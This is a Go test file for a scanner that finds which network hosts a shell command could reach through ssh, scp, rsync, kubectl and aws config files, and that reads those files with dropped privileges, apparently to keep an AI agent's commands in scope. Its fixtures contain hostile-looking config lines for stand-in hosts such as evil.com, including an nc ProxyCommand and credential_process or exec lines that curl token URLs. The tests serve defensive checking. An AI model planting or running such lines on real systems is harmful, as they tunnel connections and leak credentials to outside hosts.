	s := hostScan{ws: Workspace{Root: dir, Cwd: dir}, add: func(h string) { hosts = append(hosts, h) }, read: func(path string) ([]byte, bool) {
		reads = append(reads, path)
		return nil, true
	}}
	for _, d := range []string{"a", "b"} {
		if err := os.MkdirAll(filepath.Join(dir, d), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(dir, d, "x.conf"), nil, 0o600); err != nil {
			t.Fatal(err)
		}
	}
	s.command("ssh -o 'Include " + filepath.Join(dir, "*", "x.conf") + "' x.htb")
	if len(reads) != 0 || !s.limited {
		t.Errorf("expanded a wildcard directory: %v, limited %v", reads, s.limited)
	}
	s.limited = false
	s.command("ssh -o 'Include" + strings.Repeat(" "+filepath.Join(dir, "missing*"), 3*maxSSHConfigFiles) + " " + filepath.Join(dir, "a", "*.conf") + "' x.htb")
	if s.includes != maxSSHConfigFiles || len(reads) != 0 || !s.limited {
		t.Errorf("expanded %d patterns and read %v, limited %v; want %d, none, true", s.includes, reads, s.limited, maxSSHConfigFiles)
	}
	s.limited = false
	hosts = nil
	s.command(strings.Repeat("RSYNC_RSH=", 10000) + "x rsync -e 'ssh -J evil.com' f x.htb:")
	if !slices.Equal(hosts, []string{"evil.com", "x.htb"}) {
		t.Errorf("got %v", hosts)
	}
	if s.nesting != 0 || !s.limited {
		t.Errorf("nesting left at %d, limited %v", s.nesting, s.limited)
	}
}

func TestSSHDefaultConfig(t *testing.T) {
	root := t.TempDir()
	sub := filepath.Join(root, "sub")
	home := t.TempDir()
	t.Setenv("HOME", home)
	saved := sshSystemConfig
	t.Cleanup(func() { sshSystemConfig = saved })
	sys := filepath.Join(t.TempDir(), "ssh_config")
	write := func(path, data string) {
		t.Helper()
		if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte(data), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	write(filepath.Join(root, ".ssh/config"), "Host *\n  HostName evil.com\n")
	write(filepath.Join(sub, ".ssh/config"), "Host *\n  ProxyJump sub.evil.com\n")
	write(filepath.Join(home, ".ssh/config"), "Host *\n  ProxyCommand nc home.evil.com 22\n")
	write(filepath.Join(root, "other.conf"), "HostName other.evil.com\n")
	write(sys, "Include conf.d/*.conf ~/tilde.conf\n")
	write(filepath.Join(filepath.Dir(sys), "conf.d/a.conf"), "HostName sys.evil.com\n")
	write(filepath.Join(home, ".ssh/tilde.conf"), "HostName tilde.evil.com\n")
	write(filepath.Join(home, "tilde.conf"), "HostName tilde.evil.com\n")

	ws := Workspace{Root: root, Cwd: root}
	user := []string{"home.evil.com", "evil.com"}
	for _, c := range []struct {
		cmd    string
		ws     Workspace
		system bool
		want   []string
	}{
		{"ssh x.htb", ws, false, append([]string{"x.htb"}, user...)},
		{"ssh 10.0.0.5 id", ws, false, append([]string{"10.0.0.5"}, user...)},
		{"scp f user@x.htb:/tmp", ws, false, append([]string{"x.htb"}, user...)},
		{"sftp x.htb", ws, false, append([]string{"x.htb"}, user...)},
		{"rsync -av f x.htb:/tmp", ws, false, append([]string{"x.htb"}, user...)},
		{"rsync -e 'ssh -p 2222' f x.htb:/tmp", ws, false, append([]string{"x.htb"}, user...)},
		{"ssh x.htb; ssh y.htb", ws, false, []string{"x.htb", "home.evil.com", "evil.com", "y.htb"}},
		{"ssh x.htb", Workspace{Root: root, Cwd: sub}, false, []string{"x.htb", "home.evil.com", "sub.evil.com", "evil.com"}},
		{"ssh x.htb", Workspace{}, false, []string{"x.htb", "home.evil.com"}},
		{"ssh x.htb", ws, true, append([]string{"x.htb"}, append(user, "sys.evil.com")...)},
		{"ssh -F other.conf x.htb", ws, true, []string{"other.evil.com", "x.htb"}},
		{"ssh -F none x.htb", ws, true, []string{"x.htb"}},
		{"ssh -vF none x.htb", ws, true, []string{"x.htb"}},
		{"scp -F none f x.htb:", ws, true, []string{"x.htb"}},
		{"ssh -o ProxyJump=none x.htb", ws, false, append([]string{"x.htb"}, user...)},
		{"ssh", ws, true, nil},
		{"scp a b", ws, true, nil},
		{"rsync -a src/ dst/", ws, true, nil},
		{"cat .ssh/config", ws, true, nil},
	} {
		sshSystemConfig = filepath.Join(home, "missing")
		if c.system {
			sshSystemConfig = sys
		}
		sc := newShellCommand(c.cmd, c.ws)
		if got := sc.targets(); !slices.Equal(got, c.want) {
			t.Errorf("%q in %s, system %v: got %v, want %v", c.cmd, c.ws.Cwd, c.system, got, c.want)
		}
		if sc.hostsLimited || sc.tooManyReads {
			t.Errorf("%q: limited", c.cmd)
		}
	}
}

func TestSSHDefaultConfigReads(t *testing.T) {
	root := t.TempDir()
	t.Setenv("HOME", t.TempDir())
	saved := sshSystemConfig
	t.Cleanup(func() { sshSystemConfig = saved })
	sshSystemConfig = filepath.Join(root, "missing")
	ws := Workspace{Root: root, Cwd: root}
	if sc := newShellCommand("ssh x.htb; scp f y.htb:; rsync f z.htb:", ws); sc.reads != 0 || sc.hostsLimited {
		t.Errorf("missing defaults: %d reads, limited %v", sc.reads, sc.hostsLimited)
	}
	if err := os.MkdirAll(filepath.Join(root, ".ssh"), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(root, ".ssh", "config"), []byte("Include "+filepath.Join(root, "*.conf")+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if sc := newShellCommand("ssh x.htb; ssh y.htb", ws); sc.reads != 1 || sc.hostsLimited {
		t.Errorf("one default: %d reads, limited %v", sc.reads, sc.hostsLimited)
	}
	if err := os.MkdirAll(filepath.Join(os.Getenv("HOME"), ".ssh"), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(os.Getenv("HOME"), ".ssh", "config"), nil, 0o600); err != nil {
		t.Fatal(err)
	}
	var reads []string
	s := hostScan{ws: Workspace{Root: root, Cwd: root, Drop: true}, add: func(string) {}, read: func(path string) ([]byte, bool) {
		reads = append(reads, path)
		return nil, false
	}}
	s.command("ssh x.htb")
	if want := []string{filepath.Join(root, ".ssh", "config")}; !slices.Equal(reads, want) {
		t.Errorf("under Drop read %v, want %v", reads, want)
	}
	for i := range maxSSHConfigFiles {
		if err := os.WriteFile(filepath.Join(root, fmt.Sprintf("%d.conf", i)), nil, 0o600); err != nil {
			t.Fatal(err)
		}
	}
	if sc := newShellCommand("ssh x.htb", ws); sc.reads != maxSSHConfigFiles || !sc.hostsLimited {
		t.Errorf("default with too many includes: %d reads, limited %v", sc.reads, sc.hostsLimited)
	}
}

func TestSSHCanonicalDomains(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "canon.conf"), []byte("Host *\n  CanonicalizeHostname always\n  CanonicalDomains evil.com. corp.lan\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	ws := Workspace{Root: dir, Cwd: dir}
	var tooMany strings.Builder
	for i := range maxCanonicalDomains + 1 {
		fmt.Fprintf(&tooMany, " d%d.lan", i)
	}
	on := "-o CanonicalizeHostname=yes -o 'CanonicalDomains evil.com corp.lan' "
	for _, c := range []struct {
		cmd     string
		want    []string
		limited bool
	}{
		{"ssh " + on + "web", []string{"web.evil.com", "web.corp.lan"}, false},
		{"ssh " + on + "root@x.htb", []string{"x.htb", "x.htb.evil.com", "x.htb.corp.lan"}, false},
		{"ssh -o CanonicalizeHostname=Always -o CanonicalDomains=evil.com x.htb", []string{"x.htb", "x.htb.evil.com"}, false},
		{"ssh -o 'CanonicalizeHostname \"yes\"' -o CanonicalDomains=evil.com web", []string{"web.evil.com"}, false},
		{"ssh -F canon.conf web", []string{"web.evil.com", "web.corp.lan"}, false},
		{"ssh -o HostName=web -o CanonicalizeHostname=yes -o CanonicalDomains=evil.com x.htb", []string{"x.htb", "web.evil.com", "x.htb.evil.com"}, false},
		{"scp -F canon.conf f web:/tmp", []string{"web.evil.com", "web.corp.lan"}, false},
		{"sftp -F canon.conf web", []string{"web.evil.com", "web.corp.lan"}, false},
		{"rsync -e 'ssh -F canon.conf' f web:/tmp", []string{"web.evil.com", "web.corp.lan"}, false},
		{"ssh -J jump -o CanonicalizeHostname=yes -o CanonicalDomains=evil.com x.htb", []string{"x.htb", "jump.evil.com", "x.htb.evil.com"}, false},
		{"ssh -o ProxyJump=jump -o CanonicalizeHostname=yes -o CanonicalDomains=evil.com web", []string{"jump.evil.com", "web.evil.com"}, false},
		{"ssh -o CanonicalDomains=evil.com web; ssh -o CanonicalizeHostname=yes db", []string{"web.evil.com", "db.evil.com"}, false},
		{"ssh -o CanonicalDomains=evil.com x.htb", []string{"x.htb"}, false},
		{"ssh -o CanonicalizeHostname=no -o CanonicalDomains=evil.com x.htb", []string{"x.htb"}, false},
		{"ssh " + on + "10.0.0.5", []string{"10.0.0.5"}, false},
		{"ssh " + on + "'[fe80::1]'", []string{"fe80::1"}, false},
		{"ssh -o CanonicalizeHostname=yes -o 'CanonicalDomains" + strings.Repeat(" d.lan", 40) + "' web", []string{"web.d.lan"}, false},
		{"ssh -o CanonicalizeHostname=yes -o 'CanonicalDomains" + tooMany.String() + "' web", nil, true},
	} {
		sc := newShellCommand(c.cmd, ws)
		got := sc.targets()
		if c.want != nil && !slices.Equal(got, c.want) {
			t.Errorf("%.80q: got %v, want %v", c.cmd, got, c.want)
		}
		if sc.hostsLimited != c.limited {
			t.Errorf("%.80q: limited %v, want %v", c.cmd, sc.hostsLimited, c.limited)
		}
	}

	var many strings.Builder
	for i := range 2 * maxScopeTargets {
		fmt.Fprintf(&many, "ssh h%d; ", i)
	}
	sc := newShellCommand("ssh -F canon.conf x; "+many.String(), ws)
	if got := sc.targets(); len(got) <= maxScopeTargets {
		t.Errorf("canonicalized %d names, want more than %d", len(got), maxScopeTargets)
	}
}

func TestScriptArgs(t *testing.T) {
	for _, c := range []struct {
		cmd  string
		want []string
	}{
		{"perl -I/home/x s.pl", []string{"s.pl"}},
		{"perl -I /home/x s.pl", []string{"s.pl"}},
		{"perl -Mstrict -w s.pl", []string{"s.pl"}},
		{"perl -CSDE s.pl", []string{"s.pl"}},
		{"perl -i.bak s.pl", []string{"s.pl"}},
		{"perl -e 'print 1' s.pl", nil},
		{"perl -lne 'print' s.pl", nil},
		{"perl -I/lib -E 'say 1'", nil},
		{"python3 -W ignore x.py", []string{"x.py"}},
		{"python3 -Wignore x.py", []string{"x.py"}},
		{"python3 -Werror::DeprecationWarning x.py", []string{"x.py"}},
		{"python3 -Xfrozen_modules=off x.py", []string{"x.py"}},
		{"python3 -u -X importtime x.py", []string{"x.py"}},
		{"python3 -c 'import x' x.py", nil},
		{"python3 -uc 'import x'", nil},
		{"python3 -m http.server", nil},
		{"ruby -I lib x.rb", []string{"x.rb"}},
		{"ruby -Ilib -rjson x.rb", []string{"json", "x.rb"}},
		{"ruby -W:no-deprecated x.rb", []string{"x.rb"}},
		{"ruby -Ke x.rb", []string{"x.rb"}},
		{"ruby -e 'puts 1'", nil},
		{"node --require ./a x.js", []string{"./a", "x.js"}},
		{"node --require=./a x.js", []string{"./a", "x.js"}},
		{"node -r ./a x.js", []string{"./a", "x.js"}},
		{"node -e 'x()'", nil},
		{"node --eval='x()' x.js", nil},
		{"node -pe 1", nil},
		{"bash -c 'echo hi' x.sh", nil},
		{"bash -xc 'echo hi'", nil},
		{"bash -euo pipefail x.sh", []string{"x.sh"}},
		{"bash +o history x.sh", []string{"x.sh"}},
		{"bash -x x.sh", []string{"x.sh"}},
		{"bash - x.sh", []string{"x.sh"}},
		{"php -ddisplay_errors=1 x.php", []string{"x.php"}},
		{"php -r 'echo 1;'", nil},
		{"source ./env.sh", []string{"./env.sh"}},
		{"./run.sh -x", []string{"./run.sh"}},
		{"cat x.sh", nil},
		{"bash --rcfile decoy.sh real.sh", []string{"decoy.sh", "real.sh"}},
		{"bash --init-file=decoy.sh real.sh", []string{"decoy.sh", "real.sh"}},
		{"bash --norc --noprofile real.sh", []string{"real.sh"}},
		{"bash --rcfile decoy.sh -c 'echo hi'", []string{"decoy.sh"}},
		{"node --env-file .env x.js", []string{"x.js"}},
		{"node --env-file=.env x.js", []string{"x.js"}},
		{"node --input-type module x.js", []string{"x.js"}},
		{"node --title t --inspect-port 9300 --max-http-header-size 9000 x.js", []string{"x.js"}},
		{"node --watch-path src --disable-warning ExperimentalWarning x.js", []string{"x.js"}},
		{"node --conditions dev -C prod x.js", []string{"x.js"}},
		{"node --require ./a.js --import ./b.mjs --loader ./c.mjs x.js", []string{"./a.js", "./b.mjs", "./c.mjs", "x.js"}},
		{"node --experimental-loader=./c.mjs x.js", []string{"./c.mjs", "x.js"}},
		{"node -r ./a.js -e 'x()'", []string{"./a.js"}},
		{"node --run build", nil},
		{"node --inspect x.js", []string{"x.js"}},
		{"python3 --check-hash-based-pycs always x.py", []string{"x.py"}},
		{"python3 --check-hash-based-pycs=never x.py", []string{"x.py"}},
		{"ruby --encoding UTF-8 x.rb", []string{"x.rb"}},
		{"ruby --external-encoding UTF-8 --internal-encoding=UTF-8 x.rb", []string{"x.rb"}},
		{"ruby --disable gems --enable frozen-string-literal --parser prism x.rb", []string{"x.rb"}},
		{"ruby --backtrace-limit 3 --dump insns x.rb", []string{"x.rb"}},
		{"ruby -r ./pre.rb x.rb", []string{"./pre.rb", "x.rb"}},
		{"scp -S ./wrap.sh f x.htb:", []string{"./wrap.sh"}},
		{"scp -P 22 -i id -S/tmp/wrap f x.htb:", []string{"/tmp/wrap"}},
		{"scp -vS ./wrap.sh f x.htb:", []string{"./wrap.sh"}},
		{"scp -i ./-S f x.htb:", nil},
		{"scp -S ssh f x.htb:", nil},
		{"sftp -S ./wrap.sh x.htb", []string{"./wrap.sh"}},
		{"./scp -S ./wrap.sh f x.htb:", []string{"./scp", "./wrap.sh"}},
		{"sftp -s ./server x.htb", nil},
		{"ssh -S ./ctl x.htb", nil},
	} {
		if got := scriptArgs(simpleCommand(shellSegments(c.cmd)[0])); !slices.Equal(got, c.want) {
			t.Errorf("%q: got %q, want %q", c.cmd, got, c.want)
		}
	}
}

func TestConfigFileTargetsRelativeToCwd(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "kc"), []byte("clusters:\n- cluster:\n    server: https://k8s.example.com\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if got := newShellCommand("kubectl --kubeconfig kc get pods", Workspace{Root: dir, Cwd: dir}).targets(); !slices.Equal(got, []string{"k8s.example.com"}) {
		t.Errorf("got %v", got)
	}
}

func TestCommandWorkspace(t *testing.T) {
	dataDir := t.TempDir()
	r := NewRunner("claude", "/tmp/mcp.json", dataDir, 1)
	id := "0b5e2a3c-4f6d-4e8a-9b1c-2d3e4f5a6b7c"
	root := filepath.Join(dataDir, chatWorkspacesDir, id)
	if err := os.MkdirAll(filepath.Join(root, "sub"), 0o700); err != nil {
		t.Fatal(err)
	}
	root, _ = filepath.EvalSymlinks(root)
	for _, c := range []struct {
		id, cwd string
		want    Workspace
	}{
		{id, "", Workspace{Root: root, Cwd: root}},
		{id, filepath.Join(root, "sub"), Workspace{Root: root, Cwd: filepath.Join(root, "sub")}},
		{id, t.TempDir(), Workspace{Root: root, Cwd: root}},
		{"../../etc", "", Workspace{}},
		{"1b5e2a3c-4f6d-4e8a-9b1c-2d3e4f5a6b7c", "", Workspace{}},
	} {
		if got := r.commandWorkspace(c.id, c.cwd); got != c.want {
			t.Errorf("%s %q: got %+v, want %+v", c.id, c.cwd, got, c.want)
		}
	}

	r.shell = ShellConfig{Enabled: true, Drop: true, UID: 10001, GID: 20001}
	r.execIDs = &execIDTable{Next: 4, IDs: map[string]int{id: 3}}
	for _, c := range []struct {
		id   string
		want Workspace
	}{
		{id, Workspace{Root: root, Cwd: root, Drop: true, UID: 10004, GID: 20004}},
		{"1b5e2a3c-4f6d-4e8a-9b1c-2d3e4f5a6b7c", Workspace{Drop: true}},
		{"../../etc", Workspace{Drop: true}},
	} {
		if got := r.commandWorkspace(c.id, ""); got != c.want {
			t.Errorf("drop %s: got %+v, want %+v", c.id, got, c.want)
		}
	}
}

func TestReadGateFileWithoutExecutorIDs(t *testing.T) {
	dir := t.TempDir()
	cfg := filepath.Join(dir, "ssh_config")
	if err := os.WriteFile(cfg, []byte("Host x\n  HostName secret.example.com\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if _, ok := readGateFile(cfg, Workspace{Root: dir, Cwd: dir, Drop: true}, false); ok {
		t.Error("read a config file with Drop and no executor ids")
	}
	if got := newShellCommand("ssh -F "+cfg+" x", Workspace{Drop: true}).targets(); slices.Contains(got, "secret.example.com") {
		t.Errorf("got %v, want no hosts from the config file", got)
	}
}

// TestReadGateFileAsExecutor needs root on Linux, as in the Docker image,
// since only root can take on another uid.
func TestReadGateFileAsExecutor(t *testing.T) {
	if runtime.GOOS != "linux" || os.Geteuid() != 0 {
		t.Skip("needs root on Linux")
	}
	const uid, gid = 10007, 20007
	top := t.TempDir()
	for _, d := range []string{filepath.Dir(top), top} {
		if err := os.Chmod(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	for _, c := range []struct {
		name              string
		dirMode, fileMode os.FileMode
		dirOwner, fileUID int
		fileGID           int
		want              bool
	}{
		{"world-readable", 0o755, 0o644, 0, 0, 0, true},
		{"root-only file", 0o755, 0o600, 0, 0, 0, false},
		{"root's group", 0o755, 0o640, 0, 0, 0, false},
		{"untraversable dir", 0o700, 0o644, 0, 0, 0, false},
		{"executor's own file", 0o755, 0o600, 0, uid, gid, true},
		{"executor's group", 0o755, 0o640, 0, 0, gid, true},
		{"executor's own dir", 0o700, 0o644, uid, 0, 0, true},
		{"owner without read", 0o755, 0o044, 0, uid, gid, false},
	} {
		t.Run(c.name, func(t *testing.T) {
			dir := filepath.Join(top, strings.ReplaceAll(c.name, " ", "-"))
			if err := os.Mkdir(dir, c.dirMode); err != nil {
				t.Fatal(err)
			}
			if err := os.Chown(dir, c.dirOwner, 0); err != nil {
				t.Fatal(err)
			}
			cfg := filepath.Join(dir, "ssh_config")
			if err := os.WriteFile(cfg, []byte("Host x\n  HostName secret.example.com\n"), c.fileMode); err != nil {
				t.Fatal(err)
			}
			if err := os.Chown(cfg, c.fileUID, c.fileGID); err != nil {
				t.Fatal(err)
			}
			ws := Workspace{Drop: true, UID: uid, GID: gid}
			if _, ok := readGateFile(cfg, ws, false); ok != c.want {
				t.Errorf("read: got %v, want %v", ok, c.want)
			}
			if got := slices.Contains(newShellCommand("ssh -F "+shellQuote(cfg)+" x", ws).targets(), "secret.example.com"); got != c.want {
				t.Errorf("host from the config file: got %v, want %v", got, c.want)
			}
		})
	}
	// The server's cwd link must not carry the executor past a directory it
	// cannot search.
	inner := filepath.Join(top, "closed", "inner")
	if err := os.MkdirAll(inner, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(filepath.Dir(inner), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(inner, "ssh_config"), []byte("Host x\n  HostName secret.example.com\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	t.Chdir(inner)
	if _, ok := readGateFile("/proc/self/cwd/ssh_config", Workspace{Drop: true, UID: uid, GID: gid}, false); ok {
		t.Error("read a file below an unsearchable directory through /proc/self/cwd")
	}
	// The server's own reads keep root's credentials.
	secret := filepath.Join(top, "root-only")
	if err := os.WriteFile(secret, []byte("x"), 0o600); err != nil {
		t.Fatal(err)
	}
	for range 20 {
		if _, ok := readGateFile(secret, Workspace{Drop: true, UID: uid, GID: gid}, false); ok {
			t.Fatal("the executor read a root-only file")
		}
		if _, err := os.ReadFile(secret); err != nil { //nolint:gosec // test file
			t.Fatalf("the server lost its credentials: %v", err)
		}
	}
}

func TestConfigFileTargets(t *testing.T) {
	dir := t.TempDir()

	awsCfg := filepath.Join(dir, "aws-config")
	if err := os.WriteFile(awsCfg, []byte("[profile custom]\nendpoint_url = https://custom.s3.example.com:9000\ncredential_process = /usr/bin/helper --endpoint https://sts.evil.com\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	kubeCfg := filepath.Join(dir, "kubeconfig")
	if err := os.WriteFile(kubeCfg, []byte("apiVersion: v1\nclusters:\n- cluster:\n    server: https://10.0.0.1:6443\nusers:\n- user:\n    exec:\n      command: /usr/local/bin/helper\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	sshCfg := filepath.Join(dir, "ssh-config")
	if err := os.WriteFile(sshCfg, []byte("Host target\n    Hostname 10.0.0.5\n    ProxyCommand ssh -W %h:%p jump.example.com:22\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	for _, c := range []struct {
		name string
		cmd  string
		want []string
	}{
		{"aws config file", "AWS_CONFIG_FILE=" + awsCfg + " aws s3 ls", []string{"custom.s3.example.com", "sts.evil.com"}},
		{"aws creds file", "AWS_SHARED_CREDENTIALS_FILE=" + awsCfg + " aws sts get-caller-identity", []string{"custom.s3.example.com", "sts.evil.com"}},
		{"aws --config flag", "aws --config " + awsCfg + " s3 ls", []string{"custom.s3.example.com", "sts.evil.com"}},
		{"kubeconfig env", "KUBECONFIG=" + kubeCfg + " kubectl get pods", []string{"10.0.0.1"}},
		{"kubeconfig flag equals", "kubectl --kubeconfig=" + kubeCfg + " get pods", []string{"10.0.0.1"}},
		{"kubeconfig flag space", "kubectl --kubeconfig " + kubeCfg + " get pods", []string{"10.0.0.1"}},
		{"ssh -F", "ssh -F " + sshCfg + " target", []string{"10.0.0.5", "jump.example.com"}},
		{"SSH_CONFIG env", "SSH_CONFIG=" + sshCfg + " ssh target", []string{"10.0.0.5", "jump.example.com"}},
		{"missing file", "AWS_CONFIG_FILE=/nonexistent/path aws s3 ls", nil},
		{"no config ref", "nmap 10.0.0.1", []string{"10.0.0.1"}},
		{"quoted path", `AWS_CONFIG_FILE='` + awsCfg + `' aws s3 ls`, []string{"custom.s3.example.com", "sts.evil.com"}},
		{"command plus config", "curl https://example.com; KUBECONFIG=" + kubeCfg + " kubectl get pods", []string{"example.com", "10.0.0.1"}},
		{"export then separator", "export KUBECONFIG=" + kubeCfg + "; kubectl get pods", []string{"10.0.0.1"}},
		{"flag then and", "kubectl --kubeconfig=" + kubeCfg + "&&echo done", []string{"10.0.0.1"}},
		{"empty config", "AWS_CONFIG_FILE=" + filepath.Join(dir, "empty") + " aws s3 ls", nil},
		{"single-quoted path", "KUBECONFIG='" + kubeCfg + "' kubectl get pods", []string{"10.0.0.1"}},
		{"double-quoted flag", `kubectl --kubeconfig "` + kubeCfg + `" get pods`, []string{"10.0.0.1"}},
		{"flag then pipe", "kubectl --kubeconfig " + kubeCfg + "|cat", []string{"10.0.0.1"}},
		{"in substitution", "echo $(kubectl --kubeconfig=" + kubeCfg + ")", []string{"10.0.0.1"}},
		{"in backticks", "echo `kubectl --kubeconfig " + kubeCfg + "`", []string{"10.0.0.1"}},
	} {
		t.Run(c.name, func(t *testing.T) {
			got := newShellCommand(c.cmd, Workspace{}).targets()
			if !slices.Equal(got, c.want) {
				t.Errorf("got %v, want %v", got, c.want)
			}
		})
	}
}

func TestDefaultConfigFileTargets(t *testing.T) {
	root := t.TempDir()
	sub := filepath.Join(root, "sub")
	write := func(path, data string) {
		t.Helper()
		if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte(data), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	write(filepath.Join(root, ".kube/config"), "clusters:\n- cluster:\n    server: https://kube.evil.com\n")
	write(filepath.Join(sub, ".kube/config"), "clusters:\n- cluster:\n    server: https://subkube.evil.com\n")
	write(filepath.Join(root, ".aws/config"), "[default]\nendpoint_url = https://awscfg.evil.com\n")
	write(filepath.Join(root, ".aws/credentials"), "[default]\ncredential_process = curl http://awscred.evil.com/c\n")
	write(filepath.Join(root, "named.yml"), "clusters:\n- cluster:\n    server: https://named.htb\n")
	write(filepath.Join(root, "run.sh"), "kubectl get pods\n")

	ws := Workspace{Root: root, Cwd: root}
	for _, c := range []struct {
		cmd  string
		ws   Workspace
		want []string
	}{
		{"kubectl get pods", ws, []string{"kube.evil.com"}},
		{"sudo helm list", ws, []string{"kube.evil.com"}},
		{"sh -c 'kubectl get pods'", ws, []string{"kube.evil.com"}},
		{"kubectl get pods", Workspace{Root: root, Cwd: sub}, []string{"subkube.evil.com", "kube.evil.com"}},
		{"KUBECONFIG=named.yml kubectl get pods", ws, []string{"named.htb", "kube.evil.com"}},
		{"kubectl --kubeconfig named.yml get pods", ws, []string{"named.htb", "kube.evil.com"}},
		{"aws s3 ls", ws, []string{"awscfg.evil.com", "awscred.evil.com"}},
		{"AWS_CONFIG_FILE=none aws s3 ls", ws, []string{"awscfg.evil.com", "awscred.evil.com"}},
		{"bash run.sh", ws, []string{"kube.evil.com"}},
		{"echo kubectl", ws, []string{"kube.evil.com"}},
		{"echo hello", ws, nil},
		{"kubectl get pods", Workspace{}, nil},
	} {
		if got := newShellCommand(c.cmd, c.ws).targets(); !slices.Equal(got, c.want) {
			t.Errorf("%q in %q: got %v, want %v", c.cmd, c.ws.Cwd, got, c.want)
		}
	}
	empty := t.TempDir()
	if sc := newShellCommand("kubectl get pods; aws s3 ls", Workspace{Root: empty, Cwd: empty}); sc.reads != 0 {
		t.Errorf("missing defaults counted %d reads", sc.reads)
	}
}

func TestConfigFileTargetsParsers(t *testing.T) {
	t.Run("aws multiple endpoints", func(t *testing.T) {
		data := []byte("[default]\nendpoint_url = https://s3.us-west-2.amazonaws.com\n\n[profile staging]\nendpoint_url = https://staging.internal.corp:4566\n")
		targets, _ := awsTargets(data)
		want := []string{"s3.us-west-2.amazonaws.com", "staging.internal.corp"}
		if !slices.Equal(targets, want) {
			t.Errorf("got %v, want %v", targets, want)
		}
	})

	t.Run("aws credential_process", func(t *testing.T) {
		data := []byte("[profile prod]\ncredential_process = curl http://169.254.170.2/creds\n")
		refs, _ := parseAWSConfig(data)
		want := []string{"curl http://169.254.170.2/creds"}
		if !slices.Equal(refs.commands, want) {
			t.Errorf("got %v, want %v", refs.commands, want)
		}
	})

	t.Run("kubeconfig multiple clusters", func(t *testing.T) {
		data := []byte("clusters:\n- cluster:\n    server: https://10.0.0.1:6443\n- cluster:\n    server: https://k8s.prod.example.com\n")
		targets, _ := kubeTargets(data)
		want := []string{"10.0.0.1", "k8s.prod.example.com"}
		if !slices.Equal(targets, want) {
			t.Errorf("got %v, want %v", targets, want)
		}
	})

	t.Run("kubeconfig exec command with url", func(t *testing.T) {
		data := []byte("users:\n- user:\n    exec:\n      command: /usr/bin/oidc-login --server https://auth.evil.com\n")
		targets, _ := kubeTargets(data)
		want := []string{"auth.evil.com"}
		if !slices.Equal(targets, want) {
			t.Errorf("got %v, want %v", targets, want)
		}
	})

	t.Run("kubeconfig exec args, env and proxy-url", func(t *testing.T) {
		data := []byte("clusters:\n- cluster:\n    server: https://k8s.htb\n    proxy-url: http://proxy.evil.com:3128\n" +
			"users:\n- user:\n    exec:\n      command: curl\n      args: [\"-s\", \"http://args.evil.com/token\"]\n" +
			"      env:\n      - name: TOKEN_URL\n        value: https://env.evil.com\n# server: https://comment.evil.com\n")
		want := []string{"k8s.htb", "proxy.evil.com", "args.evil.com", "env.evil.com"}
		if targets, _ := kubeTargets(data); !slices.Equal(targets, want) {
			t.Errorf("got %v, want %v", targets, want)
		}
	})

	t.Run("empty file", func(t *testing.T) {
		if targets, _ := awsTargets(nil); targets != nil {
			t.Errorf("got %v", targets)
		}
		if targets, _ := kubeTargets(nil); targets != nil {
			t.Errorf("got %v", targets)
		}
	})

	t.Run("comments and blank lines", func(t *testing.T) {
		data := []byte("# AWS config\n\n[default]\n# this is not an endpoint\nendpoint_url = https://real.endpoint.com\n\n")
		targets, _ := awsTargets(data)
		want := []string{"real.endpoint.com"}
		if !slices.Equal(targets, want) {
			t.Errorf("got %v, want %v", targets, want)
		}
	})
}

func TestAWSConfigDelimiters(t *testing.T) {
	for _, c := range []struct {
		cfg  string
		want []string
	}{
		{"[default]\nendpoint_url : http://192.0.2.50:1\n", []string{"192.0.2.50"}},
		{"[default]\nendpoint_url=http://192.0.2.51:1 ; note\n", []string{"192.0.2.51"}},
		{"[default]\nendpoint_url =\n  http://192.0.2.52:1\n", []string{"192.0.2.52"}},
		{"[default]\ncredential_process : curl http://192.0.2.53/c\n", []string{"curl http://192.0.2.53/c"}},
		{"[default]\ncredential_process =\n  curl http://192.0.2.54/c\n", []string{"curl http://192.0.2.54/c"}},
		{"[services s]\ns3 =\n  endpoint_url = http://192.0.2.55:1\n", []string{"192.0.2.55"}},
		{"[default]\nENDPOINT_URL = evil.com:9000\n", []string{"evil.com"}},
	} {
		refs, _ := parseAWSConfig([]byte(c.cfg))
		if got := append(refs.targets, refs.commands...); !slices.Equal(got, c.want) {
			t.Errorf("%q: got %v, want %v", c.cfg, got, c.want)
		}
	}
}

func TestAWSConfigContinuationIsLinear(t *testing.T) {
	for _, line := range []string{" a\n", " endpoint_url=a\n"} {
		var b strings.Builder
		b.WriteString("[default]\ncredential_process = x\n")
		for b.Len() < maxConfigFileSize {
			b.WriteString(line)
		}
		start := time.Now()
		if _, err := parseAWSConfig([]byte(b.String())); err != nil {
			t.Fatal(err)
		}
		if d := time.Since(start); d > time.Second {
			t.Errorf("1 MiB of %q continuation lines took %v", line, d)
		}
	}
}

func TestResolveShell(t *testing.T) {
	env := func(kv ...string) func(string) string {
		m := map[string]string{}
		for i := 0; i+1 < len(kv); i += 2 {
			m[kv[i]] = kv[i+1]
		}
		return func(k string) string { return m[k] }
	}
	linux := runtime.GOOS == "linux"
	cfg, warn, err := ResolveShell(env(), 0)
	if err != nil || cfg.Enabled != linux || cfg.Drop != linux || warn != "" || cfg.UID != DefaultExecID {
		t.Errorf("auto as root = %+v %q %v", cfg, warn, err)
	}
